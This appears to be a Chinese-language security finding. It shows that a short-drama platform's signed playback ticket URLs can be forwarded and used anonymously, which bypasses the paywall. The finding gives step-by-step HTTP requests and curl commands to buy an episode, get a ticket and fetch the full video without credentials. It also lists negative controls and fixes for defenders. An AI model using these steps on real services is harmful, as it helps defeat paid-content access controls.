# 短剧客户端 playback 凭证可任意转发（付费墙只在签发时刻生效）

## 结论一句话
`POST /api/client/<siteCode>/dramas/<publicId>/episodes/<no>/playback` 返回的
`https://<STREAM_HOST>/stream?ticket=<base64url(payload)>.<32字节HMAC>`
是**纯 bearer 凭证**：服务端只验签，不校验会话 / IP / User-Agent / Referer。
任何拿到该 URL 的第三方在有效期内都能匿名拉完整视频，付费墙在签发后即失效。

## 前置条件
1. 客户端 API 域与 siteCode 已绑定 —— 请求必须带 `Origin: https://<WEB_HOST>`（缺 Origin 会被终端绑定校验拒）。
2. 一个客户端 guest 会话（guest 自助注册开放即可拿 `usr_` token）。
3. 该 guest 余额 ≥ 目标剧集金币价（管理面 `POST /api/services/{siteId}/asset-corrections` + 另一管理员 `/review` 加币，或套餐订单充值）。
4. 目标剧集已上架且 `payType=COIN`。

## 复现步骤（4 步拿票 + 1 步匿名验票）

### 1) guest 自助注册（零门槛）
```http
POST /api/client/<siteCode>/auth/guest HTTP/1.1
Host: <WEB_HOST>
Origin: https://<WEB_HOST>
Content-Type: application/json

{"installationId":"<uuid v4>","installationSecret":"<32字节base64url>","platform":"H5","deviceLabel":"ProbeBrowser"}
```
→ `HTTP 201 {"token":"usr_...","expiresAt":"...","user":{"uid":"..."}}`

### 2) 询价（确认余额与价格）
```http
POST /api/client/<siteCode>/dramas/<publicId>/episodes/<no>/quote HTTP/1.1
Host: <WEB_HOST>
Authorization: Bearer usr_...
Origin: https://<WEB_HOST>
Content-Type: application/json

{}
```
→ `HTTP 201 {"access":"COIN_REQUIRED","coins":"10","balance":"10","canAfford":true,"quoteId":"<uuid>"}`

### 3) 购买解锁
```http
POST /api/client/<siteCode>/episode-unlocks HTTP/1.1
Host: <WEB_HOST>
Authorization: Bearer usr_...
Origin: https://<WEB_HOST>
Content-Type: application/json

{"quoteId":"<上一步 quoteId>","requestId":"<uuid>","confirmed":true}
```
→ `HTTP 201 {"purchaseId":"...","status":"PURCHASED","chargedCoins":"10","balanceAfter":"0"}`

### 4) 取播放凭证
```http
POST /api/client/<siteCode>/dramas/<publicId>/episodes/<no>/playback HTTP/1.1
Host: <WEB_HOST>
Authorization: Bearer usr_...
Origin: https://<WEB_HOST>
Content-Type: application/json

{"quality":"auto"}
```
→ `HTTP 201 {"access":"OWNED","quality":"720p","durationSeconds":167,"expiresAt":"<ISO>","url":"https://<STREAM_HOST>/stream?ticket=eyJwdXJwb3NlIjoiUExBWSIs..."}`

### 5) 换干净环境匿名取流（关键判据）
```bash
# 不带 Cookie / Authorization / Referer / Origin
curl -sk -H 'Range: bytes=0-1023' \
  'https://<STREAM_HOST>/stream?ticket=<粘贴上一步 url 的 ticket>'
```
→ `HTTP 206`，`content-type: video/mp4`，
`content-range: bytes 0-1023/34971899`，前 32 字节含 `ftypisom`。

`content-range` 的总字节数等于真实文件长度 → 完整可下，不是预览片段。
拉全量：`curl -sk -o out.mp4 '<url>'` 再 `ffprobe`/`ls -l` 核对字节数。

## 判据 / 失败常见原因
- **成立**：匿名 206 + `video/mp4` + `content-range` 总长等于源文件；带与不带 Cookie 结果一致。
- 401「视频凭证无效」→ 签名或 payload 被改（说明签名强绑定，属阴性）。
- 401「凭证或观看权限已失效」→ 票过期（exp ≈ 5 分钟）或 kind 不对。
- 403 / 终端绑定错误 → 漏了 `Origin: https://<WEB_HOST>`。
- 404「视频不存在」→ mediaId / publicId 与票不匹配。
- 201 但 `access` 非 `OWNED`（如 `COIN_REQUIRED`）→ 没真买到，先补齐购买链。

## 阴性对照（必做，防止把"签名可伪造"误报成"可转发"）
| 变形 | 结果 |
|---|---|
| 签名末位翻 1 字节 | 401 视频凭证无效 |
| payload 里 episodeNo 改 2，保留原签名 | 401 |
| payload 里 exp +1d，保留原签名 | 401 |
| 去掉签名段 | 401 |
→ 签名本身强绑定（站点/对象/过期），结论只能是**观看凭证可任意转发**，不是签名可伪造。

## 修复建议（给防守方）
- ticket 内加入服务端可验的会话/设备绑定（如 usr_ 的 uid + deviceFingerprint 摘要），流端点校验；
- 或改为一次性 nonce：签发即注册，首次取流后作废，配合 Range 断点续传的会话票据；
- 缩短有效期（<60s）+ 强制 Referer/Origin 白名单（仅作纵深，不作为唯一控制）。

## 定级口径
`/stream` 单集、单人、有效期 5 分钟的凭证可转发，属"付费内容可被分享式绕过"，
在无批量枚举、无签名伪造前提下按 low 处理；若可批量获得多集/整季凭证则升 medium+。